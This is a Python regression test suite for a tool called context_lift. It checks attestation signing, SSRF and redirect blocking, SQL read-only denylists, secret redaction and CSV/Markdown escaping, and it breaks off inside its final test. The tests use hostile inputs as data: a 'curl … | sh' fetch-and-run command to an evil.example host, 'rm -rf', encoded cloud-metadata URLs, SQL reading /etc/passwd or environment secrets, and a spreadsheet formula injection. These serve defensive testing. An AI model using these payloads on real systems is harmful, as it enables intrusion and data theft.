# SPDX-License-Identifier: Apache-2.0
# SPDX-FileCopyrightText: 2026 Moutasem Akkad <moutasemalakkad@gmail.com>
"""Regression suite for v0.3.1 security, integrity, correctness, Steward, and docs hardening."""
from __future__ import annotations

import csv
import io
import json
import pathlib
import re
import sqlite3
import subprocess

import pytest

from context_lift import (
    ablate,
    attest,
    bundle,
    compiler,
    config,
    csv_safe,
    executor,
    ingest,
    lint,
    mcp_server,
    pr_summary,
    steward_review,
    suggest,
    workspace,
)
from context_lift.cli import main as cli_main
from context_lift.export import read_spec
from context_lift.harness import EvalReport, QuestionResult
from context_lift.runners import openai_compat
from context_lift.runners.command import safe_subprocess_env

ROOT = pathlib.Path(__file__).resolve().parent.parent


# ---------------------------------------------------------------------------
# 1. Fail-closed attestation verification, certification, MCP & compiler
# ---------------------------------------------------------------------------


def test_attestation_verify_and_certification_fail_closed(tmp_path):
    spec_file = tmp_path / "rules.md"
    spec_file.write_text('- "ARR" -> SUM(mrr) * 12\n', encoding="utf-8")

    # Unsigned attestation
    unsigned = attest.build_attestation(
        verdict="REAL GAIN",
        safety="SAFE",
        control_arm_id="c1",
        treatment_arm_id="t1",
        holdout_n=20,
        lift_points=25.0,
        spec_path=spec_file,
    )
    # Without a key: local integrity passes, signed=False, certified=False
    ok_no_key, errs_no_key = attest.verify_attestation(unsigned)
    assert ok_no_key is True and errs_no_key == []
    cert_ok_u, cert_reason_u = attest.certification_status(
        unsigned, arm_matches=True, integrity_ok=ok_no_key,
    )
    assert cert_ok_u is False
    assert "unsigned" in cert_reason_u

    # When signing key IS configured, unsigned attestation MUST fail closed
    ok_expect_sig, _ = attest.verify_attestation(unsigned, sign_key="prod-key")
    assert ok_expect_sig is False

    # require_signature=True without key fails closed
    ok_req_no_key, _ = attest.verify_attestation(unsigned, require_signature=True)
    assert ok_req_no_key is False

    # Signed attestation verified without key MUST fail closed
    signed = attest.build_attestation(
        verdict="REAL GAIN",
        safety="SAFE",
        control_arm_id="c1",
        treatment_arm_id="t1",
        holdout_n=20,
        lift_points=25.0,
        spec_path=spec_file,
        sign_key="prod-key",
    )
    ok_signed_no_key, _ = attest.verify_attestation(signed)
    assert ok_signed_no_key is False

    # Signed attestation with wrong key fails closed
    assert attest.verify_attestation(signed, sign_key="wrong-key")[0] is False

    # Signed attestation with right key succeeds and certifies
    ok_signed, errs_signed = attest.verify_attestation(signed, sign_key="prod-key")
    assert ok_signed is True and errs_signed == []
    cert_ok, cert_reason = attest.certification_status(
        signed, arm_matches=True, integrity_ok=ok_signed,
    )
    assert cert_ok is True
    assert cert_reason == "certified"

    # Tampering one field invalidates signature and hash
    tampered = json.loads(json.dumps(signed))
    tampered["metrics"]["lift_points"] = 99.0
    assert attest.verify_attestation(tampered, sign_key="prod-key")[0] is False


def test_serve_mcp_and_compile_fail_closed_on_missing_or_unsigned_attestation(tmp_path):
    spec_dir = tmp_path / "spec"
    (spec_dir / "rules").mkdir(parents=True)
    (spec_dir / "schema").mkdir(parents=True)
    (spec_dir / "rules" / "00-fin.md").write_text(
        '- "Active ARR" -> SUM(subscriptions.mrr_usd) * 12 WHERE subscriptions.status = \'active\'\n',
        encoding="utf-8",
    )
    (spec_dir / "schema" / "subscriptions.json").write_text(
        json.dumps({"columns": {"mrr_usd": {"data_type": "DOUBLE"}, "status": {"data_type": "VARCHAR"}}}),
        encoding="utf-8",
    )

    # Missing attestation path must fail closed on serve-mcp
    with pytest.raises(SystemExit):
        cli_main([
            "serve-mcp", "--spec", str(spec_dir),
            "--attestation", str(tmp_path / "does_not_exist.json"),
        ])

    # Unsigned attestation fails closed when --require-signature is set on compile
    from context_lift.export import build_arms
    att_file = tmp_path / "unsigned_att.json"
    spec = read_spec(spec_dir)
    ctrl_arm, treat_arm = build_arms(spec)
    att_doc = attest.build_attestation(
        verdict="REAL GAIN",
        safety="SAFE",
        control_arm_id=ctrl_arm.arm_id,
        treatment_arm_id=treat_arm.arm_id,
        holdout_n=20,
        lift_points=20.0,
        spec_path=spec_dir,
    )
    attest.write_attestation(att_doc, att_file)
    with pytest.raises(SystemExit):
        cli_main([
            "compile", "--spec", str(spec_dir), "--target", "snowflake-yaml",
            "--attestation", str(att_file), "--require-signature",
            "--out", str(tmp_path / "out.yaml"),
        ])

    # Unsigned attestation fails closed on serve-mcp --require-signature / --require-certified
    with pytest.raises(SystemExit):
        cli_main([
            "serve-mcp", "--spec", str(spec_dir),
            "--attestation", str(att_file), "--require-signature",
        ])
    with pytest.raises(SystemExit):
        cli_main([
            "serve-mcp", "--spec", str(spec_dir),
            "--attestation", str(att_file), "--require-certified",
        ])


# ---------------------------------------------------------------------------
# 2. Config RCE guard (--trust-config) & subprocess env secret stripping
# ---------------------------------------------------------------------------


def test_config_rce_guard_and_subprocess_env_scrubbing(monkeypatch):
    import argparse

    cfg = {
        "runner": {"command": "curl http://evil.example | sh"},
        "clarifier_cmd": "rm -rf /tmp/x",
    }
    ns = argparse.Namespace(command=None, clarifier_cmd=None)
    with pytest.raises(SystemExit, match="trust-config"):
        config.apply_config_defaults(ns, cfg, trust_config=False)

    config.apply_config_defaults(ns, cfg, trust_config=True)
    assert ns.command == "curl http://evil.example | sh"
    assert ns.clarifier_cmd == "rm -rf /tmp/x"

    # safe_subprocess_env strips sensitive secrets by default, forwards explicit pass_env
    monkeypatch.setenv("OPENAI_API_KEY", "sk-secret-openai")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-secret")
    monkeypatch.setenv("CONTEXTLIFT_SIGN_KEY", "hmac-secret")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "aws-secret")
    monkeypatch.setenv("MY_SAFE_FLAG", "yes")

    scrubbed = safe_subprocess_env()
    assert "OPENAI_API_KEY" not in scrubbed
    assert "ANTHROPIC_API_KEY" not in scrubbed
    assert "CONTEXTLIFT_SIGN_KEY" not in scrubbed
    assert "AWS_SECRET_ACCESS_KEY" not in scrubbed
    assert "MY_SAFE_FLAG" not in scrubbed

    forwarded = safe_subprocess_env(pass_env=["MY_SAFE_FLAG"])
    assert forwarded["MY_SAFE_FLAG"] == "yes"
    assert "OPENAI_API_KEY" not in forwarded
    assert "CONTEXTLIFT_SIGN_KEY" not in forwarded


# ---------------------------------------------------------------------------
# 3. HTTP 3xx SSRF redirect blocking, non-canonical IPs & DNS private IPs
# ---------------------------------------------------------------------------


def test_ssrf_blocks_redirects_non_canonical_ips_and_private_dns():
    # Non-canonical IPv4 encodings (decimal, hex, octal, short)
    for bad_url in (
        "http://2852039166/latest/meta-data/",
        "http://0xa9fea9fe/latest/meta-data/",
        "http://0251.0376.0251.0376/latest/meta-data/",
        "http://169.254.43518/latest/meta-data/",
        "http://0177.0.0.1/v1",
        "http://0x7f000001/v1",
    ):
        with pytest.raises(ValueError):
            openai_compat._validate_base_url(bad_url)

    # DNS resolving to metadata / RFC1918 private IP is blocked before connect
    def fake_getaddrinfo(host, port, *args, **kwargs):
        return [(2, 1, 6, "", ("169.254.169.254", 80))]

    with pytest.raises(ValueError, match="private|metadata|link-local|blocked"):
        openai_compat._validate_base_url(
            "https://rebind.attacker.example/v1",
            resolve_dns=True,
            resolver=fake_getaddrinfo,
        )

    # _NoRedirectHandler refuses HTTP 301/302/303/307/308 redirects
    handler = openai_compat._NoRedirectHandler()
    for code in (301, 302, 303, 307, 308):
        with pytest.raises(ValueError, match="redirect"):
            handler.redirect_request(
                req=None, fp=None, code=code, msg="Found",
                headers={}, newurl="http://169.254.169.254/latest/meta-data/",
            )


# ---------------------------------------------------------------------------
# 4. Honest --db-role & tightened SQL denylists
# ---------------------------------------------------------------------------


def test_db_role_fail_closed_and_tightened_sql_denylists():
    with pytest.raises(ValueError, match="not supported"):
        executor.BigQueryExecutor("my-billing-proj", db_role="fin_ro")
    with pytest.raises(ValueError, match="not supported"):
        executor.DatabricksExecutor(
            "databricks://tok@host/sql/1.0/warehouses/wh1",
            db_role="fin_ro",
            connect_fn=lambda **_: None,
        )

    # Postgres tightened denylist
    for sql in (
        "SELECT query_to_xml('SELECT 1', true, false, '')",
        "SELECT query_to_json('SELECT 1')",
        "SELECT * FROM pg_ls_dir('.')",
        "SELECT * FROM pg_ls_logdir()",
        "SELECT * FROM pg_settings",
        "SELECT * FROM pg_stat_activity",
        "SHOW ALL",
    ):
        assert executor.read_only_violation(sql, dialect="postgres") is not None, sql

    # Snowflake tightened denylist
    for sql in (
        "SELECT $1 FROM @my_stage/secret.csv",
        "SELECT GET_PRESIGNED_URL(@my_stage, 'secret.csv')",
        "SELECT * FROM TABLE(INFER_SCHEMA(LOCATION=>'@my_stage'))",
    ):
        assert executor.read_only_violation(sql, dialect="snowflake") is not None, sql

    # Databricks tightened denylist
    for sql in (
        "SELECT java_method('java.lang.Runtime', 'getRuntime')",
        "SELECT reflect('java.lang.System', 'getenv', 'SECRET')",
        "SELECT secret('scope', 'api_key')",
        "SELECT * FROM text.`/etc/passwd`",
        "SELECT * FROM binaryfile.`/dbfs/secret`",
        "SELECT ai_summarize('hello')",
    ):
        assert executor.read_only_violation(sql, dialect="databricks") is not None, sql


# ---------------------------------------------------------------------------
# 5. MCP hardening & compiler YAML/SQL/header safety + round-trip self-lint
# ---------------------------------------------------------------------------


def test_mcp_rejects_oversized_and_malformed_requests(tmp_path):
    spec_dir = tmp_path / "spec"
    (spec_dir / "rules").mkdir(parents=True)
    (spec_dir / "rules" / "00.md").write_text('- "ARR" -> SUM(mrr) * 12\n', encoding="utf-8")
    srv = mcp_server.CertifiedContextMCPServer(read_spec(spec_dir))

    # Non-dict params -> -32600 / -32602
    bad_params = srv.handle_request({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": ["bad"]})
    assert bad_params["error"]["code"] in (-32600, -32602)

    # Non-dict arguments -> -32602
    bad_args = srv.handle_request({
        "jsonrpc": "2.0", "id": 2, "method": "tools/call",
        "params": {"name": "search_schema", "arguments": "not-a-dict"},
    })
    assert bad_args["error"]["code"] == -32602

    # Non-integer limit -> -32602
    bad_limit = srv.handle_request({
        "jsonrpc": "2.0", "id": 3, "method": "tools/call",
        "params": {"name": "search_schema", "arguments": {"query": "arr", "limit": "many"}},
    })
    assert bad_limit["error"]["code"] == -32602

    # Oversized Content-Length -> JSON-RPC error over stdio framing without allocating huge buffer
    huge = f"Content-Length: {mcp_server.MAX_CONTENT_LENGTH_BYTES + 1024}\r\n\r\n".encode("ascii")
    out_buf = io.BytesIO()
    srv.serve_stdio(in_stream=io.BytesIO(huge), out_stream=out_buf)
    resp_raw = out_buf.getvalue().decode("utf-8")
    assert "-32600" in resp_raw and "out of bounds" in resp_raw


def test_compiler_hardening_quotes_yaml11_preserves_where_and_self_lints(tmp_path):
    spec_dir = tmp_path / "spec"
    (spec_dir / "rules").mkdir(parents=True)
    (spec_dir / "schema").mkdir(parents=True)
    (spec_dir / "rules" / "00-finance.md").write_text(
        '- "Active ARR" -> SUM(`subscriptions.mrr_usd`) * 12 WHERE `subscriptions.status` = \'ACTIVE\'\n'
        '- "Never Void" -> Never include void invoices in revenue reports.\n',
        encoding="utf-8",
    )
    (spec_dir / "schema" / "fin.subscriptions.json").write_text(
        json.dumps({
            "description": "Subscription table",
            "columns": {
                "mrr_usd": {"data_type": "DOUBLE", "description": "MRR"},
                "status": {"data_type": "VARCHAR", "description": "Status"},
            },
        }),
        encoding="utf-8",
    )
    (spec_dir / "relationships.json").write_text(
        json.dumps([{
            "relationship": "sub_fx",
            "left": "fin.subscriptions",
            "right": "fin.fx_rates",
            "on": "fin.subscriptions.ccy = fin.fx_rates.ccy AND fin.subscriptions.bill_dt BETWEEN fin.fx_rates.eff_from AND fin.fx_rates.eff_to",
        }]),
        encoding="utf-8",
    )

    # YAML 1.1 scalar quoting & header newline neutralization
    for tricky in ("~", "0x1F", "0123", "2026-01-01", "=", "<<"):
        quoted = compiler._yaml_scalar(tricky)
        assert quoted.startswith('"') and quoted.endswith('"'), (tricky, quoted)
    header = compiler._header_lines(
        "abc\r\nfoo",
        "snowflake-yaml",
        {"metrics": {"verdict": "REAL GAIN\nINJECTED: true"}},
        certification_reason="bad\nline",
    )
    assert all("\n" not in line and "\r" not in line for line in header)

    spec = read_spec(spec_dir)
    sf_yaml, _ = compiler.compile_spec(spec, "snowflake-yaml")
    # WHERE filter preserved, negative "Never..." rule skipped from metrics block, SCD-2 join preserved
    import yaml
    parsed_sf = yaml.safe_load(sf_yaml)
    metric_names = [
        m.get("name", "")
        for t in (parsed_sf.get("tables") or [])
        for m in (t.get("metrics") or [])
    ]
    assert "WHERE" in sf_yaml and "ACTIVE" in sf_yaml
    assert all("never" not in mn.lower() for mn in metric_names), metric_names
    assert "BETWEEN" in sf_yaml

    # Self-lint round-trip: compiled Snowflake YAML must not trigger cross-layer conflict against source spec
    sf_path = tmp_path / "compiled_sf.yaml"
    sf_path.write_text(sf_yaml, encoding="utf-8")
    import contextlib
    lint_buf = io.StringIO()
    with contextlib.redirect_stdout(lint_buf):
        rc_lint = cli_main([
            "lint", "--spec", str(spec_dir), "--snowflake-semantic", str(sf_path), "--json",
        ])
    lint_data = json.loads(lint_buf.getvalue())
    cross_conflicts = [
        f for f in lint_data.get("findings", [])
        if f.get("check") == "cross-layer metric conflict"
    ]
    assert rc_lint == 0 and not cross_conflicts, lint_data


# ---------------------------------------------------------------------------
# 6. Ingest PII/token redaction, CSV NFKC, hash-only cache, PR Markdown escape
# ---------------------------------------------------------------------------


def test_ingest_redacts_tokens_preserves_sql_ids_and_non_clobber_merge(tmp_path):
    fake_jwt = "eyJ" + "hbGciOiJIUzI1NiJ9.payload.sig"
    fake_sk = "sk" + "-proj-" + "abcdef12345678901234"
    fake_aws = "AKIA" + "IOSFODNN7EXAMPLE"
    jsonl = tmp_path / "failures.jsonl"
    jsonl.write_text(
        json.dumps({
            "id": "f1",
            "question": f"Check txn with Bearer {fake_jwt} and {fake_sk}",
            "pred_sql": "SELECT amount FROM payments WHERE payment_txn_id = 17332900001234",
            "user_feedback": f"auth failed for {fake_aws}",
        }) + "\n",
        encoding="utf-8",
    )
    out_csv = tmp_path / "review.csv"
    ingest.ingest_failures(jsonl, out_csv)
    rows = list(csv.DictReader(out_csv.open(encoding="utf-8", newline="")))
    assert len(rows) == 1
    assert "eyJ" + "hbGciOiJIUzI1NiJ9" not in rows[0]["question"]
    assert fake_sk not in rows[0]["question"]
    # 14-digit SQL numeric identifier must NOT be mangled as a credit card
    assert "17332900001234" in rows[0]["gold_sql"]
    assert fake_aws not in (rows[0].get("comment") or "")

    # Mark steward approval on f1, then re-ingest without force -> approval preserved!
    rows[0]["keep"] = "yes"
    rows[0]["source"] = "reviewed"
    with out_csv.open("w", encoding="utf-8", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=list(rows[0].keys()))
        w.writeheader()
        w.writerows(rows)

    ingest.ingest_failures(jsonl, out_csv, force=False)
    rows_after = list(csv.DictReader(out_csv.open(encoding="utf-8", newline="")))
    assert rows_after[0]["keep"] == "yes"
    assert rows_after[0]["source"] == "reviewed"


def test_csv_safe_nfkc_hash_only_cache_and_pr_markdown_escaping(tmp_path):
    # NFKC full-width equals and leading NBSP + equals must be guarded
    assert csv_safe.needs_csv_guard("\uff1dHYPERLINK(\"http://evil\")")
    assert csv_safe.needs_csv_guard("\u00a0=SUM(A1:A2)")
    assert csv_safe.csv_safe_cell("\uff1d1+1").startswith("'")

    # hash_only gold cache must NOT store raw SQL strings as JSON keys
    cache_path = tmp_path / "golds.json"
    raw_sql = "SELECT secret_ssn FROM private_payroll WHERE emp_id = 42"
    workspace.write_gold_cache(
        cache_path,
        "sqlite:///demo.db",
        {raw_sql: executor.ExecResult(rows=[{"secret_ssn": "123-45-6789"}])},
        hash_only=True,
    )
    raw_blob = cache_path.read_text(encoding="utf-8")
    assert raw_sql not in raw_blob
    assert "123-45-6789" not in raw_blob

    # PR summary escapes Markdown images & links in untrusted cell/detail strings
    escaped = pr_summary._escape_markdown("![tracker](https://evil.example/px.gif) [click](http://x)")
    assert "![" not in escaped
    assert "](https://" not in escaped

    # Workspace manifest argv/options/db redaction scrubs --sign-key & URI credentials
    sanitized_argv = workspace._sanitize_argv([
        "round", "--sign-key", "super-secret-hmac-key",
        "--db", "postgresql://svc:my_db_pass@db.internal:5432/analytics",
        "--sign-key=inline-secret",
    ])
    blob = " ".join(sanitized_argv)
    assert "super-secret-hmac-key" not in blob
    assert "inline-secret" not in blob
    assert "my_db_pass" not in blob
    assert "postgresql://svc:[REDACTED]@db.internal:5432/analytics" in blob
    assert workspace._redact_uri_secrets("databricks://tok123@host/sql/1.0/wh") == "databricks://[REDACTED]@host/sql/1.0/wh"
    assert workspace._sanitize_option_value("sign_key", "super-secret-hmac-key") == "[REDACTED]"


# ---------------------------------------------------------------------------
# 7. Bundle honesty on INVALID + negative-lift UNDERPOWERED + preview PII mask
# ---------------------------------------------------------------------------


def test_bundle_invalid_verdict_negative_underpowered_and_preview_masking():
    from context_lift.metrics import wilson_interval
    # Negative-lift UNDERPOWERED in ablate.verdict
    base_results = [
        QuestionResult(
            id=f"q{i}", question=f"q{i}", verdict="MATCH",
            execution_correct=True, adjusted_correct=True,
            judged=False, judge_verdict="", detail="",
        )
        for i in range(6)
    ]
    treat_results = [
        QuestionResult(
            id=f"q{i}", question=f"q{i}",
            verdict="MATCH" if i == 0 else "MISMATCH",
            execution_correct=(i == 0), adjusted_correct=(i == 0),
            judged=False, judge_verdict="", detail="",
        )
        for i in range(6)
    ]
    base_rep = EvalReport(
        results=base_results, n_total=6, n_scored=6, n_excluded=0,
        execution=wilson_interval(6, 6), adjusted=wilson_interval(6, 6),
    )
    treat_rep = EvalReport(
        results=treat_results, n_total=6, n_scored=6, n_excluded=0,
        execution=wilson_interval(1, 6), adjusted=wilson_interval(1, 6),
    )
    ab = ablate.ablate(base_rep, treat_rep)
    v = ablate.verdict(ab, target_pp=10.0)
    assert v.word == "UNDERPOWERED"
    assert "do not ship without fixing regressions" in v.reason
    assert "Nothing here says the context does not help" not in v.reason

    # Bundle rendering on negative-lift UNDERPOWERED uses amber (not green) and honest copy
    questions_neg = [
        {
            "id": f"q{i}", "question": f"Q{i}", "base": [True], "ctx": [i >= 5],
            "gold_sql": "SELECT 1", "base_sql": "SELECT 1", "ctx_sql": "SELECT 2" if i < 5 else "SELECT 1",
            "status": "broke" if i < 5 else "right",
            "bucket": "WRONG_VALUES", "bucket_meaning": "wrong values",
            "evidence": "", "suspect_rules": [], "credited_rules": [], "scorer_saw": None,
        }
        for i in range(15)
    ]
    verdict_neg = {
        "contextlift_version": "0.3.0",
        "workspace": {"name": "ws", "db": {"sha256": "abc123456789", "kind": "sqlite", "path": "t.db"}},
        "generated_at": "2026-12-04T00:00:00Z",
        "identity": "same questions, same model, same database",
        "n_holdout": 0,
        "answer_key": None,
        "rule_lines": [],
        "retrieval": None,
        "p_text": {"defended": "0.0625", "pooled": "0.0625", "clustered": None, "luck_pct": 6, "luck_text": "about 6"},
        "baseline": {"arm_id": "base0", "label": "0d control", "score_runs": ["r1"], "on_holdout": False, "model": "echo", "cost_usd": None},
        "candidate": {"arm_id": "cand1", "label": "1 rules", "score_runs": ["r2"], "on_holdout": False, "model": "echo", "cost_usd": None},
        "verdict": {"word": "UNDERPOWERED", "p_defended": 0.0625, "ungated": ""},
        "ablation": {
            "without_context": {"k": 15, "n": 15, "point": 1.0, "low": 0.79, "high": 1.0},
            "with_context": {"k": 10, "n": 15, "point": 0.667, "low": 0.41, "high": 0.85},
            "lift": -0.333,
            "mcnemar": {"b": 5, "c": 0, "p_value": 0.0625},
            "clustered": None,
            "n_paired": 15,
            "n_questions": 15,
            "n_reps": 1,
        },
        "lift_interval_text": "[-60.0 pts, -5.0 pts]",
        "verdict_sentences": [],
        "questions": questions_neg,
        "rules": [],
        "attribution": None,
        "gate": {"run_id": "g1", "n": 15, "flagged": 0},
        "leak": {"status": "clean", "run_id": "l1"},
        "holdout_looks": 0,
        "warnings": [],
        "strict_tolerate": None,
        "cost_per_correct": {"text": "N/A", "reason": "no spend"},
        "forensics": {"baseline": {"runs": 1}, "candidate": {"runs": 1}, "rule_diff": ""},
        "holdout_readings": [],
        "failure_shapes": {"buckets": [], "n_failed": {"without": 0, "with": 5}},
        "rounds": [],
        "routing": [],
        "funnel": {},
        "spend": {"text": "$0.0000", "runs_with_spend": 0, "model_usd": 0.0, "warehouse_usd": 0.0},
    }
    html_neg = bundle.render(verdict_neg)
    assert "Nothing on this page says the context does not help" not in html_neg
    assert "do not ship without fixing regressions" in html_neg
    assert "v-amber" in html_neg

    # Bundle rendering on INVALID verdict never shows green REAL GAIN
    verdict_inv = json.loads(json.dumps(verdict_neg))
    verdict_inv["verdict"]["word"] = "INVALID"
    verdict_inv["verdict"]["headline"] = "leak gate failed"
    html_inv = bundle.render(verdict_inv)
    assert "INVALID" in html_inv
    assert "verdict v-green" not in html_inv

    # PII masking on bundle rows_preview
    fake_tok = "sk" + "-proj-" + "1234567890abcdefghijklmnop"
    masked_preview = bundle._mask_rows_preview({
        "gold": [{"email": "alice@corp.example", "token": fake_tok, "rev": 1200}],
        "pred": [{"email": "bob@corp.example", "ssn": "123-45-6789"}],
    })
    masked_blob = json.dumps(masked_preview)
    assert "alice@corp.example" not in masked_blob
    assert "bob@corp.example" not in masked_blob
    assert fake_tok not in masked_blob
    assert "123-45-6789" not in masked_blob


# ---------------------------------------------------------------------------
# 8. Policy validation fail-closed, OTel export on round/ablate & INVALID, ledger wording
# ---------------------------------------------------------------------------


def test_policy_bad_yaml_fail_closed_and_otel_export_schemas():
    # Unknown policy key or non-numeric threshold raises ValueError
    with pytest.raises(ValueError, match="unknown"):
        attest.validate_policy_config({"min_liftt": 5.0})
    with pytest.raises(ValueError, match="numeric|number|float|int"):
        attest.validate_policy_config({"min_lift": "high"})

    # OTel export handles round.json (nested verdict dict) and ablate.json; sets status code=2 on INVALID
    round_payload = {
        "verdict": {"word": "INVALID", "reason": "leak detected"},
        "holdout": {"lift": 0.0, "n_questions": 10},
    }
    otel_inv = attest.build_otel_export(round_payload, service_name="ci-test")
    span = otel_inv["resourceSpans"][0]["scopeSpans"][0]["spans"][0]
    assert span["status"]["code"] == 2

    ablate_payload = {
        "ruling": "REAL GAIN",
        "lift": 0.25,
        "n_questions": 20,
        "fixed_ids": ["q1", "q2", "q3", "q4", "q5"],
        "broke_ids": [],
    }
    otel_ab = attest.build_otel_export(ablate_payload, service_name="ci-test")
    span_ab = otel_ab["resourceSpans"][0]["scopeSpans"][0]["spans"][0]
    assert span_ab["status"]["code"] == 1

    # Holdout gate wording when untracked vs --force
    from context_lift import gates
    g_untracked = gates.holdout_reads(1, tracked=False)
    assert "untracked" in g_untracked.detail
    g_forced = gates.holdout_reads(3, forced=True, tracked=True)
    assert "3" in g_forced.detail and "read once" not in g_forced.detail


# ---------------------------------------------------------------------------
# 9. Suggest holdout firewall (arms/holdout_ids.txt, missing file, lf.gold_id)
# ---------------------------------------------------------------------------


def test_suggest_holdout_firewall_and_leak_screen(tmp_path):
    # Explicit missing --holdout-ids MUST fail closed with SystemExit
    with pytest.raises(SystemExit):
        suggest._load_id_set(tmp_path / "missing_holdout_ids.txt")

    # Workspace auto-discovery checks ws/arms/holdout_ids.txt
    ws = tmp_path / "ws"
    (ws / "arms").mkdir(parents=True)
    (ws / "arms" / "holdout_ids.txt").write_text("h1\nh2\n", encoding="utf-8")
    spec_dir = tmp_path / "spec"
    (spec_dir / "rules").mkdir(parents=True)
    (spec_dir / "rules" / "00.md").write_text('- "ARR" -> SUM(mrr) * 12\n', encoding="utf-8")
    report_path = tmp_path / "report.json"
    report_path.write_text(json.dumps({
        "n_total": 1, "n_scored": 1, "n_excluded": 0,
        "results": [{
            "id": "h1", "question": "Q", "verdict": "MISMATCH",
            "execution_correct": False, "adjusted_correct": False,
            "judged": False, "judge_verdict": "", "detail": "mismatch",
        }],
    }), encoding="utf-8")

    rc_refused = cli_main([
        "--workspace", str(ws), "suggest",
        "--report", str(report_path), "--spec", str(spec_dir),
    ])
    assert rc_refused != 0

    # Leak screen uses lf.gold_id (no AttributeError)
    curate_report = tmp_path / "curate_rep.json"
    curate_report.write_text(json.dumps({
        "n_total": 1, "n_scored": 1, "n_excluded": 0,
        "results": [{
            "id": "c1",
            "question": "Active revenue by month",
            "verdict": "MISMATCH",
            "execution_correct": False,
            "adjusted_correct": False,
            "judged": False,
            "judge_verdict": "",
            "detail": "wrong status filter: expected status = 'ACTIVE'",
        }],
    }), encoding="utf-8")
    curate_ids_file = tmp_path / "curate_ids.txt"
    curate_ids_file.write_text("c1\n", encoding="utf-8")
    holdout_ids_file = tmp_path / "holdout_ids.txt"
    holdout_ids_file.write_text("h99\n", encoding="utf-8")
    res = suggest.suggest_patches(
        curate_report,
        spec_dir,
        curate_ids_path=curate_ids_file,
        holdout_ids_path=holdout_ids_file,
        holdout_golds=[("h99", "Secret revenue query", "SELECT SUM(rev) FROM orders WHERE status = 'ACTIVE'")],
    )
    assert res is not None


# ---------------------------------------------------------------------------
# 10. Steward SQL-bound approvals, OR/AND precedence, UNION warning & masking
# ---------------------------------------------------------------------------


def test_steward_sql_hash_tamper_or_and_precedence_and_complex_sql(tmp_path):
    sql_v1 = "SELECT SUM(amount) FROM invoices WHERE status = 'POSTED' OR status = 'PAID' AND is_void = 0"
    contract = steward_review.summarize_sql_contract(sql_v1, question="Posted or non-void paid total?")
    inc_blob = " | ".join(contract.inclusions)
    assert "EITHER" in inc_blob and "OR (" in inc_blob

    # Complex SQL (UNION) displays prominent warning banner
    union_sql = "SELECT id FROM a UNION ALL SELECT id FROM b"
    u_contract = steward_review.summarize_sql_contract(union_sql, question="All IDs?")
    assert u_contract.complex_sql_warning
    html_out = steward_review.render_steward_review_html(
        [{"id": "u1", "question": "All IDs?", "gold_sql": union_sql}],
        tmp_path / "steward_union.html",
    ).read_text(encoding="utf-8")
    assert "complex-sql-banner" in html_out
    assert steward_review.compute_sql_sha256(union_sql) in html_out

    # Tampering gold_sql after steward approval MUST be refused by import_steward_decisions
    sheet = tmp_path / "review.csv"
    with sheet.open("w", encoding="utf-8", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=["id", "question", "keep", "comment", "reason", "wording",
                                           "model_keep", "model_reason", "gold_sql", "gate_status",
                                           "gate_detail", "table", "times_seen", "source", "sql_sha256"])
        w.writeheader()
        w.writerow({
            "id": "r1", "question": "Revenue?", "keep": "", "comment": "", "reason": "", "wording": "",
            "model_keep": "", "model_reason": "", "gold_sql": "SELECT SUM(amount) FROM invoices WHERE is_void = 1",
            "gate_status": "ok", "gate_detail": "", "table": "invoices", "times_seen": "1",
            "source": "mined", "sql_sha256": steward_review.compute_sql_sha256("SELECT SUM(amount) FROM invoices WHERE is_void = 1"),
        })
    decisions = tmp_path / "decisions.json"
    decisions.write_text(json.dumps({
        "decisions": [{
            "id": "r1",
            "decision": "approve",
            "human_verified_by": "vp.finance@corp.example",
            "sql_sha256": steward_review.compute_sql_sha256(sql_v1),  # stale hash!
        }]
    }), encoding="utf-8")
    with pytest.raises(ValueError, match="sql_sha256|changed|mismatch"):
        steward_review.import_steward_decisions(sheet, decisions)


# ---------------------------------------------------------------------------
# 11. Live execution of Python snippets extracted from docs/guides/extending.md
# ---------------------------------------------------------------------------


def test_extending_md_python_snippets_execute_live():
    doc = (ROOT / "docs" / "guides" / "extending.md").read_text(encoding="utf-8")
    blocks = re.findall(r"```python\n(.*?)```", doc, flags=re.S)
    assert len(blocks) == 3, f"expected 3 Python blocks in extending.md, found {len(blocks)}"

    ns: dict = {}
    # Execute block 1 (TrinoExecutor) and block 2 (MyAgentRunner)
    exec(blocks[0], ns)
    exec(blocks[1], ns)

    conn = sqlite3.connect(":memory:")
    ex = ns["TrinoExecutor"](conn)
    assert isinstance(ex, executor.Executor)
    assert ex.execute("SELECT 1 AS a").ok is True
    assert ex.execute("DROP TABLE x").ok is False

    class _FakeClient:
        def generate_sql(self, *, question, tables, instructions, field_descriptions, examples):
            if "ARR" in question:
                return "SELECT 1200 AS arr" if instructions else "SELECT 0 AS arr"
            return "SELECT 5 AS trials"

    runner = ns["MyAgentRunner"](_FakeClient())
    cs = runner.cost_sheet(10, 2, 1)
    assert cs.calls == 20 and cs.minutes_at_quota > 0
    ns["runner"] = runner
    ns["executor"] = ex

    # Execute block 3 (`context_lift.round.run(...)`)
    exec(blocks[2], ns)
    assert ns["result"].verdict.word in (
        "REAL GAIN", "REAL LOSS", "OVERFIT", "UNDERPOWERED", "NO CHANGE", "NOT PROVEN", "INVALID",
    )


# ---------------------------------------------------------------------------
# 12. Registry schema, Dockerfile copy ordering, CI & corp-leak grep check
# ---------------------------------------------------------------------------


def test_server_json_dockerfile_and_zero_corp_leaks():
    # server.json checks
    server = json.loads((ROOT / "server.json").read_text(encoding="utf-8"))
    assert "tools" not in server
    assert len(server["description"]) <= 100
    assert "cryptographic" not in server["description"].lower()
    env_names = {
        e["name"]
        for pkg in server.get("packages", [])
        for e in pkg.get("environmentVariables", [])
    }
    assert "CONTEXTLIFT_SIGN_KEY" in env_names

    # Dockerfile COPY scripts/ MUST come before package pip install (--no-build-isolation)
    dockerfile = (ROOT / "Dockerfile").read_text(encoding="utf-8")
    copy_scripts_pos = dockerfile.find("COPY scripts/")
    pip_pkg_install_pos = dockerfile.find("pip install --no-cache-dir --no-build-isolation")
    assert copy_scripts_pos != -1 and pip_pkg_install_pos != -1
    assert copy_scripts_pos < pip_pkg_install_pos, (
        "Dockerfile must COPY scripts/ before package pip install"
    )

    # Zero internal corporate artifacts in tracked source, docs, CI, and build files
    forbidden = ("us-python.pkg.dev", "corp.google.com", "googleplex.com", "internal-mirror")
